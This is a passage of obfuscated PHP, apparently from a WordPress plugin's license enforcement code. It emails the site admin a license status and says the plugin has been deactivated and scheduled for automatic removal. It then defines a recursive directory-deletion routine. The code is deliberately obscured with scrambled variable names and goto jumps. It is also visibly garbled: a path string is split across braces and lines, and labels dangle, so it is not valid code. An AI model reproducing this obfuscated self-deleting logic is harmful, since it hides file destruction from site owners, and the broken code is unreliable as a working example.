    $Xc2b_ = 'Hi Admin,\\n\\n' . 'License: ' . $oXIxX['license_key'] . '\\n' . 'Status: ' . $oXIxX['status'] . '\\n' . (!empty($oXIxX['reason']) ? 'Reason: ' . $oXIxX['reason'] . '\\n' : '') . 'Site URL: ' . home_url() . '\\n\\n' . 'Plugin has been deactivated and scheduled for removal automatically.';
    @wp_mail($aOSCn, $ocS13, $Xc2b_);
}
private function delete_directory($ij9jd) {
    if (is_dir($ij9jd)) {
        goto lR3eC;
    }
    return false;
    lR3eC: $jOqMv = array_diff(scandir($ij9jd), ['.', '..']);
    foreach ($jOqMv as $NDZZb) {
        $LbeRZ = "{$ij9jd
    }
    \57{$NDZZb
}
";
if (is_dir($LbeRZ)) {
    goto h9Adf;
}
unlink($LbeRZ);
goto Z6CT6;
h9Adf: delete_directory($LbeRZ);
Z6CT6: xZjpy:
}
moTd8: return rmdir($ij9jd);
}
}